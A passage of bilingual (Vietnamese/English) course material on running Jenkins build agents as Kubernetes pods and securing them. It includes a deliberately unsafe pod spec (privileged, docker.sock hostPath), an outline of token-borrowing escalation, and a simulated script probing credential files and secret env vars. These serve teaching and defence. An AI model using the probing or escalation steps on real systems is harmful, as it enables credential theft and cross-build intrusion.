  ['cpu', 'memory'].every((k) =&gt; c.resources.limits?.[k] &amp;&amp; c.resources.limits[k] === c.resources.requests?.[k]));
console.log(&#96;lớp QoS: &#36;{duDu ? 'Guaranteed' : 'Burstable'}&#96;);

const tran = {
  pods: Number(quota.pods),
  'requests.cpu': cpu(quota['requests.cpu']),
  'requests.memory': mem(quota['requests.memory']),
  'limits.memory': mem(quota['limits.memory']),
};
const dung = { pods: 0, 'requests.cpu': 0, 'requests.memory': 0, 'limits.memory': 0 };
console.log('--- 5 build bấm cùng lúc, chưa build nào xong');
for (let so = 1; so &lt;= 5; so++) {
  const them = { pods: 1, ...tong };
  const vuot = Object.keys(tran).filter((k) =&gt; dung[k] + them[k] &gt; tran[k]);
  if (vuot.length) {
    console.log(&#96;build #&#36;{so}: API từ chối tạo pod (403), vượt &#36;{vuot.join(', ')}&#96;);
    continue;
  }
  for (const k of Object.keys(tran)) dung[k] += them[k];
  console.log(&#96;build #&#36;{so}: tạo được pod (đã giữ &#36;{dung['requests.cpu']}m/&#36;{tran['requests.cpu']}m CPU)&#96;);
}</code></pre>
<p><code>node 01-tinh-pod.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải Kubernetes thật) — cộng request/limit và ResourceQuota theo kubernetes.io/docs
  jnlp   request 100m CPU, 256Mi | limit RAM 512Mi
  node   request 500m CPU, 512Mi | limit RAM 1Gi
  redis  request 100m CPU, 64Mi | limit RAM 128Mi
một pod build xin: 700m CPU, 832Mi RAM; trần RAM 1664Mi
lớp QoS: Burstable
--- 5 build bấm cùng lúc, chưa build nào xong
build #1: tạo được pod (đã giữ 700m/2000m CPU)
build #2: tạo được pod (đã giữ 1400m/2000m CPU)
build #3: API từ chối tạo pod (403), vượt requests.cpu
build #4: API từ chối tạo pod (403), vượt requests.cpu
build #5: API từ chối tạo pod (403), vượt requests.cpu</div>
<p>Dòng <code>lớp QoS</code> trong output: <strong>QoS</strong> (Quality of Service, hạng chất lượng dịch vụ) là hạng ưu tiên Kubernetes gán cho pod, dùng khi node thiếu tài nguyên; nói chung hạng thấp dễ bị đuổi trước. <code>Guaranteed</code> (cao nhất): <em>mọi</em> container có request bằng limit cho cả CPU và RAM. <code>BestEffort</code> (thấp nhất): không container nào khai request hay limit. Còn lại là <code>Burstable</code> (ở giữa), như pod này: có khai, nhưng không đặt limit CPU và limit RAM lớn hơn request.</p>
<table>
<thead><tr><th>Ví dụ khai cho mọi container</th><th>Hạng</th></tr></thead>
<tbody>
<tr><td>request và limit đều là <code>500m</code> CPU, <code>1Gi</code> RAM</td><td><code>Guaranteed</code></td></tr>
<tr><td>request <code>500m</code> CPU, <code>512Mi</code> RAM; limit RAM <code>1Gi</code></td><td><code>Burstable</code></td></tr>
<tr><td>không có khối <code>resources</code></td><td><code>BestEffort</code></td></tr>
</tbody>
</table>
<p>Mô phỏng giữ ba quy tắc: cộng theo container, quota tính tổng của namespace, vượt thì từ chối. Nó <strong>bỏ qua</strong>: chỗ trống trên node, init container (container chạy trước), pod khác trong namespace, và cách plugin thử lại. Kết quả: chỉ hai pod chạy cùng lúc, nút thắt là <code>requests.cpu</code>. Muốn thêm build đồng thời thì giảm request cho đúng nhu cầu đo được, hoặc xin tăng quota, không phải bấm lại.</p>
<p><code>kubectl</code> sinh được YAML mẫu để đối chiếu bằng mắt với tệp mình viết; lệnh này không kiểm tệp của bạn. Nó dựng YAML từ tham số trên dòng lệnh và không gửi đi đâu (<code>--dry-run=client</code>), không hề đọc <code>k8s/agent-ns.yaml</code>. Tệp <code>04-kubectl.sh</code>, chạy bằng <code>bash 04-kubectl.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
export KUBECONFIG=/dev/null
kubectl create namespace jenkins-agents --dry-run=client -o yaml
echo "---"
kubectl create quota tran-build -n jenkins-agents &#92;
  --hard=pods=5,requests.cpu=2,requests.memory=4Gi,limits.memory=6Gi &#92;
  --dry-run=client -o yaml</code></pre>
<div class="out">apiVersion: v1
kind: Namespace
metadata:
  name: jenkins-agents
spec: {}
status: {}
---
apiVersion: v1
kind: ResourceQuota
metadata:
  name: tran-build
  namespace: jenkins-agents
spec:
  hard:
    limits.memory: 6Gi
    pods: "5"
    requests.cpu: "2"
    requests.memory: 4Gi
status: {}</div>
<p>Dòng <code>export KUBECONFIG=/dev/null</code> bảo đảm lệnh không đụng cụm nào bạn đang đăng nhập. So hai bên: tên, namespace và bốn dòng <code>hard</code> của quota phải giống tệp của bạn. Nhãn Pod Security và LimitRange không có trong output vì lệnh không được bảo sinh ra chúng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — không khai tài nguyên cho "đỡ phải nghĩ".</strong> Pod không có request lẫn limit thuộc lớp <code>BestEffort</code> (cố được tới đâu hay tới đó): scheduler không giữ chỗ cho nó, và khi node thiếu bộ nhớ nó nằm trong nhóm dễ bị đuổi trước. Build đỏ ngẫu nhiên, chạy lại thì xanh. Cách làm: khai request theo số đo thật, đặt limit RAM, rồi chỉnh dần.</p></div>

<h3>Pod mất thì cái gì mất theo</h3>
<ul>
<li><strong>Cache npm/Maven.</strong> Ổ tạm mất cùng pod, build nào cũng tải lại. Muốn giữ thì gắn một PVC (phiếu xin ổ đĩa lâu dài) hoặc dùng proxy kho gói gần cụm. Ổ đĩa trong cụm sẽ học kỹ ở <a href="/courses/kubernetes/learn?lessonSlug=k8s-5-1-volume">Kubernetes 5.1</a>.</li>
<li><strong>Hiện trường khi hỏng.</strong> Lưu báo cáo test và tệp cần xem bằng khối <code>post</code> (bài 2.5). Pod template có trường <code>podRetention</code> (giữ pod), nhận các giá trị như <code>never()</code>, <code>onFailure()</code>, <code>always()</code>; đặt ở mẫu dùng chung khi cần soi, nhớ trả lại.</li>
<li><strong>Mẫu dùng chung.</strong> Quản trị viên định nghĩa pod template trong cấu hình cloud, Jenkinsfile kế thừa bằng <code>inheritFrom 'ten-mau'</code> rồi chỉ ghi phần khác. Theo README, pipeline declarative <em>không</em> tự kế thừa mẫu cha, và <code>yamlMergeStrategy</code> mặc định là <code>override()</code>.</li>
</ul>

<h3>Góc kẻ xấu: pod template là một quyền</h3>
<p>Ai sửa được Jenkinsfile hay <code>ci/pod.yaml</code> thì viết được pod mình muốn. Nếu cụm không chặn, họ xin <code>privileged</code> (chế độ đặc quyền) hoặc <code>hostPath</code> (gắn thẳng ổ đĩa của node) và với tới máy đang chạy build của đội khác. Có ba lớp rào:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Rào 1</span><span class="lz-t">Cụm từ chối</span><span class="lz-d">Nhãn <code>pod-security.kubernetes.io/enforce: baseline</code> trên namespace cấm container privileged và hostPath. Đây là rào chính, người viết pipeline không tắt được.</span></div>
<div class="lz-step"><span class="lz-k">Rào 2</span><span class="lz-t">Không để chìa khoá trong tầm tay</span><span class="lz-d">Tài khoản có quyền nằm ngoài namespace agent. <code>automountServiceAccountToken: false</code> thêm một lớp chống sơ ý.</span></div>
<div class="lz-step"><span class="lz-k">Rào 3</span><span class="lz-t">Người review</span><span class="lz-d">Đọc mọi thay đổi pod template như đọc mã.</span></div>
</div>
<p>Hiểu đúng rào 2. Dòng <code>automountServiceAccountToken: false</code> <strong>chỉ chống sơ ý, không chống người cố tình</strong>: ai sửa được <code>ci/pod.yaml</code> thì xoá được nó, hoặc đổi thành <code>true</code>. Pod chỉ dùng được ServiceAccount <em>cùng namespace</em> với nó. Giả sử tài khoản <code>jenkins</code> đặt ngay trong <code>jenkins-agents</code>:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Sửa pod.yaml</span><span class="lz-d">Thêm <code>serviceAccountName: jenkins</code> và <code>automountServiceAccountToken: true</code>. Baseline không cấm hai dòng này.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Pod cầm token</span><span class="lz-d">Mã trong build đọc được token có quyền tạo, exec pod và đọc Secret.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Sang build khác</span><span class="lz-d">Exec vào pod đang build của người khác.</span></div>
</div>
<p>Vì vậy bài đặt tài khoản ở namespace <code>jenkins</code>: trong <code>jenkins-agents</code> không có tài khoản tên đó để mượn. README của plugin yêu cầu pod agent không chạy bằng tài khoản có quyền trên chính namespace của nó; cách đáp ứng là <em>đừng cấp quyền</em> cho tài khoản nào trong <code>jenkins-agents</code>, kể cả <code>default</code>. Điều vẫn còn: người đó <strong>vẫn mount được mọi Secret trong namespace agent</strong> bằng cách ghi nó vào pod template (volume hoặc biến môi trường), không cần token hay quyền RBAC nào của pod. Nên coi mọi Secret trong <code>jenkins-agents</code> là thứ ai sửa được pipeline đều đọc được.</p>
<p>Một chương trình nhắc việc cho người review, tệp <code>03-soi-pod.mjs</code>:</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import yaml from 'js-yaml';

let tong = 0;
for (const tep of process.argv.slice(2)) {
  const { spec } = yaml.load(fs.readFileSync(tep, 'utf8'));
  const loi = [];
  if (spec.automountServiceAccountToken !== false) loi.push('pod: chưa tắt automountServiceAccountToken');
  for (const v of spec.volumes ?? []) if (v.hostPath) loi.push(&#96;pod: hostPath &#36;{v.hostPath.path} (ổ đĩa của node)&#96;);
  for (const c of spec.containers) {
    const bao = (y) =&gt; loi.push(&#96;&#36;{c.name}: &#36;{y}&#96;);
    if (!c.resources?.requests || !c.resources?.limits?.memory) bao('thiếu request hoặc limit RAM');
    if (c.securityContext?.privileged) bao('privileged');
    if (c.name === 'jnlp') {
      if (c.command || c.args) bao('ghi đè command/args của container agent');
      continue;
    }
    if (!c.image.includes(':') || c.image.endsWith(':latest')) bao(&#96;ảnh "&#36;{c.image}" không ghim phiên bản&#96;);
    if (/^(node|maven)&#92;b/.test(c.image) &amp;&amp; !c.command) bao('ảnh công cụ không có command giữ container sống');
  }
  console.log(&#96;== &#36;{tep}: &#36;{loi.length} chỗ cần hỏi lại&#96;);
  for (const l of loi) console.log(&#96;  &#36;{l}&#96;);
  tong += loi.length;
}
process.exitCode = tong ? 1 : 0;</code></pre>
<p>Tệp <code>pod-xau.yaml</code> gom các thói xấu:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
spec:
  containers:
    - name: jnlp
      command: ["sleep"]
      args: ["99d"]
    - name: node
      image: node
      securityContext:
        privileged: true
      volumeMounts:
        - { name: sock, mountPath: /var/run/docker.sock }
  volumes:
    - name: sock
      hostPath: { path: /var/run/docker.sock }</code></pre>
<p><code>node 03-soi-pod.mjs ci/pod.yaml pod-xau.yaml</code>:</p>
<div class="out">== ci/pod.yaml: 0 chỗ cần hỏi lại
== pod-xau.yaml: 8 chỗ cần hỏi lại
  pod: chưa tắt automountServiceAccountToken
  pod: hostPath /var/run/docker.sock (ổ đĩa của node)
  jnlp: thiếu request hoặc limit RAM
  jnlp: ghi đè command/args của container agent
  node: thiếu request hoặc limit RAM
  node: privileged
  node: ảnh "node" không ghim phiên bản
  node: ảnh công cụ không có command giữ container sống</div>
<p>Nó chỉ soi một tệp theo vài luật tự viết. Nó không thấy mẫu kế thừa hay YAML ghi thẳng trong Jenkinsfile, nên không thay được rào ở cụm. Ba tệp YAML của bài cũng đã được đọc lại bằng js-yaml, script shell qua shellcheck:</p>
<div class="out">ci/pod.yaml: Pod
k8s/agent-ns.yaml: Namespace, ResourceQuota, LimitRange
k8s/jenkins-rbac.yaml: ServiceAccount, Role, RoleBinding
shellcheck 04-kubectl.sh: 0 cảnh báo</div>
<p>Còn controller thì giữ token tạo pod. Lỗ hổng CVE-2024-23897 (Jenkins Security Advisory ngày 24/01/2024) cho phép đọc tệp tuỳ ý trên controller qua CLI. Bài học: cập nhật controller theo advisory, và cấp cho token đó đúng một namespace, không cấp quyền cả cụm. Cô lập build không tin cậy học tiếp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>.</p>

<h3>Build đứng hoặc đỏ: nhìn đâu trước</h3>
<p>Quay lại câu "treo 15 phút". Đi theo đúng đường đi sáu bước ở trên: pod có được tạo không, có được xếp chỗ không, agent có nối về không.</p>
<pre><code class="language-bash">kubectl --context kind-jgc -n jenkins-agents get pods
kubectl --context kind-jgc -n jenkins-agents describe pod &lt;ten-pod&gt;
kubectl --context kind-jgc -n jenkins-agents logs &lt;ten-pod&gt; -c jnlp
kubectl --context kind-jgc -n jenkins-agents get events --sort-by=.lastTimestamp
kubectl --context kind-jgc -n jenkins-agents describe resourcequota
(cd ../lab &amp;&amp; docker compose logs jenkins) | grep -iE 'exceeded quota|forbidden|violates PodSecurity'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có cụm) — trên máy bạn, cần thấy:</strong> nếu pod còn đó, <code>describe pod</code> có phần Events ở cuối giải thích vì sao chưa chạy; <code>logs -c jnlp</code> cho biết agent nối về được hay không; <code>describe resourcequota</code> cho cột đã dùng và cột trần. Nếu <em>không có pod nào</em> vì API từ chối (quota, Pod Security), lỗi 403 chỉ trả về cho bên gọi là Jenkins, <code>get events</code> không có gì để xem: đọc Console Output và log controller (lệnh cuối), tìm <code>exceeded quota</code> hoặc <code>forbidden</code>. <strong>Đạt khi:</strong> bạn chỉ ra được build kẹt ở bước nào trong sáu bước.</p></div>
<table>
<thead><tr><th>Thấy</th><th>Hay do</th><th>Thử</th></tr></thead>
<tbody>
<tr><td>Không có pod nào</td><td>Vượt quota (<code>exceeded quota</code>); Pod Security từ chối (<code>violates PodSecurity</code>); thiếu quyền (<code>forbidden</code>); cloud chưa nối được</td><td>Console Output và log controller; <code>describe resourcequota</code>; Test Connection</td></tr>
<tr><td><code>Pending</code></td><td>Không node đủ request</td><td>Phần Events của <code>describe pod</code></td></tr>
<tr><td><code>ImagePullBackOff</code></td><td>Sai tên/tag ảnh, thiếu quyền registry (kho ảnh)</td><td>Kiểm dòng <code>image</code>. Pod đã bị xoá thì đọc Console Output hoặc <code>get events --sort-by=.lastTimestamp</code></td></tr>
<tr><td>Pod chạy, build vẫn chờ agent</td><td>Agent không gọi về được Jenkins</td><td>Jenkins URL, WebSocket, <code>logs -c jnlp</code></td></tr>
<tr><td>Container <code>node</code> thoát ngay</td><td>Thiếu <code>command: sleep</code></td><td>Xem lại pod template</td></tr>
<tr><td><code>sh</code> treo khi vào <code>container()</code></td><td>Khác uid</td><td><code>runAsUser</code> mức pod</td></tr>
<tr><td><code>OOMKilled</code></td><td>Vượt limit RAM</td><td>Đo rồi nâng limit, hoặc giảm số tiến trình test song song</td></tr>
</tbody>
</table>

<h3>cuongthai.com: có cần không</h3>
<div class="note-ct"><p>cuongthai.com chạy Docker Compose trên một VPS 6 GB, ảnh build ở máy nhà, GitHub Actions chỉ lint và typecheck. Không có hàng đợi build nào để cần pod theo nhu cầu, và dựng cụm trên VPS đó sẽ giành RAM với app đang phục vụ người dùng. Bài học dùng được ngay là thói quen <em>khai trần tài nguyên</em>: VPS từng giết build vì hết RAM (exit 137) khi build song song. Pod agent đáng dùng khi công ty <em>đã có</em> cụm và người vận hành nó, nhiều đội build chung, lượng build lên xuống mạnh. Chỉ vì Jenkins mà dựng cụm mới thì vài agent đứng sẵn thường rẻ công hơn.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Đội platform (đội lo nền chung) giữ cloud, namespace, quota và vài pod template chuẩn; đội dự án kế thừa.</li>
<li>Namespace riêng cho agent, tách khỏi namespace chạy app; build production thường tách riêng nữa.</li>
<li>Cloud có thể bật tuỳ chọn "Restrict pipeline support to authorized folders" để chỉ folder (thư mục job) được phép mới dùng cụm.</li>
<li>Ảnh lấy từ registry nội bộ, ghim phiên bản; pod template nằm trong Git và được review.</li>
<li>Controller thường chỉ giữ token ít quyền, thay đổi RBAC phải có người duyệt.</li>
<li>Intern hay được giao: "build Pending", "thêm container cho bước quét", "nâng limit RAM cho test bị OOM" (kèm số đo, không đoán).</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/Fresher) Agent trên Kubernetes khác agent cố định thế nào?</strong><br>Trả lời mẫu: pod được tạo cho build rồi xoá, môi trường sạch và co giãn theo số build; đổi lại có thời gian khởi động và cache không tự sống. Đào sâu: "vì sao build đầu chậm hơn?" Lỗi hay gặp: nói pod luôn nhanh hơn.</p>
<p><strong>2. (Intern/Fresher) Container <code>jnlp</code> để làm gì?</strong><br>Trả lời mẫu: chạy agent và nối về controller; không bọc <code>container()</code> và không đặt <code>defaultContainer</code> thì bước chạy ở đó. Đào sâu: "vì sao ghi đè <code>command</code> của nó thì hỏng?" (agent không còn được khởi động). Lỗi hay gặp: tưởng <code>jnlp</code> là một cổng mạng.</p>
<p><strong>3. (1–2 năm) Request và limit khác nhau thế nào, đặt cho build ra sao?</strong><br>Trả lời mẫu: request để xếp chỗ, limit là trần; CPU quá trần bị bóp, RAM quá trần bị giết; đo mức dùng thật rồi đặt. Đào sâu: "quota đầy thì thấy gì khác với node đầy?" Lỗi hay gặp: nói quá limit CPU thì pod bị giết.</p>
<p><strong>4. (3+ năm) Cho mọi đội tự viết pod YAML có an toàn không?</strong><br>Trả lời mẫu: chỉ khi cụm tự chặn: Pod Security, quota, RBAC tối thiểu, tách namespace theo mức tin cậy, giới hạn folder được dùng cloud. Đào sâu: "token của Jenkins lộ thì sao?" Lỗi hay gặp: trông vào review là đủ.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab/b32</code> lưu <code>ci/pod.yaml</code>, <code>k8s/agent-ns.yaml</code>, <code>01-tinh-pod.mjs</code>; chạy <code>npm install js-yaml@4</code> rồi <code>node 01-tinh-pod.mjs</code>.</li>
<li>Đổi request CPU của container <code>node</code> từ <code>500m</code> thành <code>250m</code>. Đoán trước được mấy pod và vướng trần nào, rồi chạy kiểm.</li>
<li>Lưu <code>pod-xau.yaml</code> và <code>03-soi-pod.mjs</code>. Chạy trên một bản sao, sửa dần tới khi còn 0 chỗ.</li>
<li>Nếu máy đủ khoẻ: làm "Chạy thử từng bước 1 và 2", rồi cố tình đổi tag ảnh <code>node</code> thành một tag không tồn tại. <em>Trước khi build</em>, mở sẵn một cửa sổ chạy <code>kubectl --context kind-jgc -n jenkins-agents get pods -w</code>. Thấy <code>ImagePullBackOff</code> thì <code>describe pod</code> ngay: plugin thường tự kết thúc pod agent và huỷ việc đang chờ. Nếu pod đã mất, đọc Console Output hoặc chạy <code>kubectl --context kind-jgc -n jenkins-agents get events --sort-by=.lastTimestamp</code>. Xong thì <code>kind delete cluster --name jgc</code>.</li>
</ol><p><strong>Đạt khi:</strong> bước 2 in ba dòng "tạo được pod" và hai build bị từ chối vì <code>limits.memory</code>; bước 3 in "0 chỗ cần hỏi lại"; bước 4 (nếu làm) bạn thấy lỗi kéo ảnh và xoá được cụm.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Pod template (mẫu pod)</span><span class="v">Mô tả pod mà plugin sẽ tạo cho build.</span></div>
<div class="kv"><span class="k">jnlp container (container agent)</span><span class="v">Container chạy agent, nối pod với controller.</span></div>
<div class="kv"><span class="k">sidecar (container đi kèm)</span><span class="v">Dịch vụ phụ chạy cạnh container làm việc trong cùng pod.</span></div>
<div class="kv"><span class="k">request / limit (mức xin / mức trần)</span><span class="v">Request để xếp chỗ, limit để chặn khi chạy.</span></div>
<div class="kv"><span class="k">ResourceQuota (hạn mức namespace)</span><span class="v">Trần tổng tài nguyên và số đối tượng của một namespace.</span></div>
<div class="kv"><span class="k">ServiceAccount / RBAC (tài khoản máy / phân quyền theo vai)</span><span class="v">Danh tính của phần mềm và những việc nó được làm trong cụm.</span></div>
<div class="kv"><span class="k">emptyDir (ổ tạm của pod)</span><span class="v">Thư mục sinh và mất cùng pod, các container dùng chung.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Plugin Kubernetes tạo một pod cho build, agent trong pod gọi về controller, xong thì pod bị xoá.</li>
<li>Các container trong một pod chung workspace và chung địa chỉ mạng, nên phải tránh trùng cổng và khác uid.</li>
<li>Container công cụ cần lệnh giữ sống; sidecar chạy lệnh của chính nó; đừng ghi đè lệnh của <code>jnlp</code>.</li>
<li>Request quyết định có được xếp chỗ không, limit RAM bị vượt thì bị giết, quota đầy thì pod không được tạo.</li>
<li>Pod template là một quyền: cụm phải tự chặn bằng Pod Security, quota và RBAC tối thiểu.</li>
</ul>

<h3>Nguồn và đọc thêm</h3>
<a class="link-card" href="https://plugins.jenkins.io/kubernetes/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Kubernetes plugin (Jenkins)</span><span class="lc-sub">Pod template, jnlp, container(), kế thừa và gỡ lỗi.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/kubernetes/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Pipeline steps — Kubernetes</span><span class="lc-sub">Tham số của bước container và podTemplate.</span></span>
</a>
<a class="link-card" href="https://raw.githubusercontent.com/jenkinsci/kubernetes-plugin/master/src/main/kubernetes/service-account.yml" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">service-account.yml (plugin)</span><span class="lc-sub">Ví dụ ServiceAccount và Role.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/configuration/manage-resources-containers/" target="_blank" rel="noopener">
  <span class="lc-ico">📏</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Resource management</span><span class="lc-sub">Request, limit, đơn vị và chuyện gì xảy ra khi vượt.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/policy/resource-quotas/" target="_blank" rel="noopener">
  <span class="lc-ico">🧮</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Resource quotas</span><span class="lc-sub">Trần theo namespace.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/security/pod-security-standards/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Pod Security Standards</span><span class="lc-sub">Mức baseline cấm đúng những gì.</span></span>
</a>
<a class="link-card" href="https://kind.sigs.k8s.io/docs/user/quick-start/" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">kind — Quick start</span><span class="lc-sub">Cài, tạo và xoá cụm trên máy.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">Thông báo chính thức về CVE-2024-23897.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.3 — Agent security: never build on the controller, isolating untrusted builds|||3.3 — Bảo mật agent: không build trên controller, cô lập build không tin cậy",
      slug: "jgc-3-3-bao-mat-agent",
      type: "LESSON",
      isFreePreview: true,
      description: "Giữ build xa controller, nhận PR lạ mà không trao khoá, dùng agent một lần và chặn chiều mạng ra — kèm demo chạy thật.",
      content: `${SL('jgc-03-3')}
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.3 · Agent security</span>
<h2>A build runs other people's code, so the build machine must hold nothing worth taking and must not be able to call out anywhere it likes</h2>
<p class="lead">This lesson answers: why the controller is the thing to keep furthest from every build; how to accept a pull request (PR, a request to merge code) from a stranger without handing over keys; what a "one-off" agent really wipes; and why outbound network traffic must be blocked too. Afterwards you can place each kind of build on the right machine and point out the holes in an existing Jenkins.</p>

<p>First-week internship scene: your mentor says "our Jenkins also builds PRs from an outside partner, check whether anything is dangerous". You find a single agent that both tests PRs and deploys (ships the new version) to production. Builds are green and nobody complains. This lesson gives you four questions to check with.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — self-hosted runner security</a>: a PR runs the very code inside the PR; a long-lived machine keeps files from earlier jobs; a container is not a security boundary by itself. This lesson does not repeat that. It covers where Jenkins differs: the controller holds every secret, PR "trust" only picks a Jenkinsfile, a label is not a permission, and blocking outbound traffic.</p></div>

<p>Keep in mind from earlier lessons: the built-in node (the controller machine acting as a build place) should have 0 executors (slots that run work), see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>; credentials (secrets Jenkins stores for you) are encrypted but the decryption key sits on the same machine, see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">lesson 1.3</a>; a PR from a fork (someone else's copy of the repository) still runs the PR's code, see <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">lesson 2.4</a>.</p>

<h3>Analogy: a garage that accepts unknown cars</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Controller = the office with the key safe</span><span class="v">Holds the books and every key. Customers and unknown cars never get in.</span></div>
<div class="kv"><span class="k">Agent = a repair bay</span><span class="v">The dirty and dangerous work happens here.</span></div>
<div class="kv"><span class="k">Untrusted build = a car of unknown origin</span><span class="v">Something may be hidden inside. Do not park it next to the safe.</span></div>
<div class="kv"><span class="k">Ephemeral (one-off) agent = a bay built new for each car</span><span class="v">Torn down afterwards. The next car never touches what the last one left.</span></div>
<div class="kv"><span class="k">Egress (outbound traffic) = the exit gate</span><span class="v">Check what leaves, not only who enters.</span></div>
</div>

<h3>The map: three trust zones</h3>
<p>A <strong>trust zone</strong> is a group of machines for which you accept the same level of risk. The root rule: code in a lower zone must not touch the things of a higher zone.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Control zone</span><span class="lz-v">The controller. Configuration, plugins (extensions), all credentials, history. Runs no build commands.</span></div>
<div class="lz-layer"><span class="lz-k">Release zone</span><span class="lz-v">Agents that build official versions and deploy. Only reviewed code already merged into the main branch.</span></div>
<div class="lz-layer"><span class="lz-k">Untrusted zone</span><span class="lz-v">Agents running PRs, especially from forks. No keys, no shared cache, outbound traffic blocked, deleted when done.</span></div>
</div>
<p>The dangerous arrow points upwards: a test script in a PR reads the deploy key, or leaves something behind that the release build will swallow.</p>

<h3>The controller has power over every secret</h3>
<p>The Jenkins <em>Controller Isolation</em> page says builds running on the built-in node have the same level of access to the controller file system as the Jenkins process itself. And <code>JENKINS_HOME</code> (the Jenkins data folder) holds both <code>credentials.xml</code> and the keys that decrypt it.</p>
<p>Let us <em>see</em> the difference. Create the folder <code>jgc-lab/b33</code>. Save <code>pr-la.sh</code>, which plays the part of a <code>ci/test.sh</code> sent by a stranger. It prints only the <em>names</em> of what it can reach (its Vietnamese labels mean "valuable environment variables", "valuable files under HOME", "readable", "none"):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Plays a ci/test.sh sent by a stranger in a pull request. Prints NAMES only, never values.
set -euo pipefail

echo "  biến môi trường đáng tiền:"
env | cut -d= -f1 | grep -E 'TOKEN|PASSWORD|SECRET|KEY' | sort | sed 's/^/    /' || echo "    (không có)"

echo "  tệp đáng tiền dưới HOME:"
thay=0
for tep in secrets/master.key credentials.xml .ssh/deploy_key .npmrc .docker/config.json; do
  if [ -r "$HOME/$tep" ]; then
    echo "    đọc được ~/$tep"
    thay=1
  fi
done
[ "$thay" = 1 ] || echo "    (không có)"</code></pre>
<p>The file <code>01-ke-la-thay-gi.mjs</code> runs that script in three prepared places; every secret is a fake file:</p>
<pre><code class="language-javascript">// REALLY runs a "stranger's" script in three prepared places. Every secret is a fake file containing "gia" (fake).
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const script = fileURLToPath(new URL('pr-la.sh', import.meta.url));
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc33-'));

const choChay = [
  ['A. build ngay trên controller (HOME = JENKINS_HOME)',
    ['secrets/master.key', 'credentials.xml'], {}],
  ['B. agent sống lâu, từng dùng để deploy',
    ['.ssh/deploy_key', '.npmrc', '.docker/config.json'], { REGISTRY_PASSWORD: 'gia' }],
  ['C. agent dùng một lần, không được cấp gì',
    [], {}],
];

try {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — ba thư mục HOME dựng sẵn trên một máy, bí mật đều là giả');
  for (const [i, [ten, tep, bien]] of choChay.entries()) {
    const home = path.join(goc, String(i));
    for (const t of ['.', ...tep]) {
      if (t === '.') { fs.mkdirSync(home); continue; }
      fs.mkdirSync(path.dirname(path.join(home, t)), { recursive: true });
      fs.writeFileSync(path.join(home, t), 'gia&#92;n');
    }
    // env is built from scratch: nothing is inherited from the real machine
    const env = { PATH: process.env.PATH, HOME: home, BUILD_NUMBER: '7', ...bien };
    console.log(&#96;== &#36;{ten}&#96;);
    process.stdout.write(execFileSync('bash', [script], { env, encoding: 'utf8' }));
  }
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 01-ke-la-thay-gi.mjs</code> (macOS, Linux, or WSL on Windows). The first line says it is a SIMULATION. A = build directly on the controller; B = long-lived agent once used for deploys; C = one-off agent that was granted nothing:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — ba thư mục HOME dựng sẵn trên một máy, bí mật đều là giả
== A. build ngay trên controller (HOME = JENKINS_HOME)
  biến môi trường đáng tiền:
    (không có)
  tệp đáng tiền dưới HOME:
    đọc được ~/secrets/master.key
    đọc được ~/credentials.xml
== B. agent sống lâu, từng dùng để deploy
  biến môi trường đáng tiền:
    REGISTRY_PASSWORD
  tệp đáng tiền dưới HOME:
    đọc được ~/.ssh/deploy_key
    đọc được ~/.npmrc
    đọc được ~/.docker/config.json
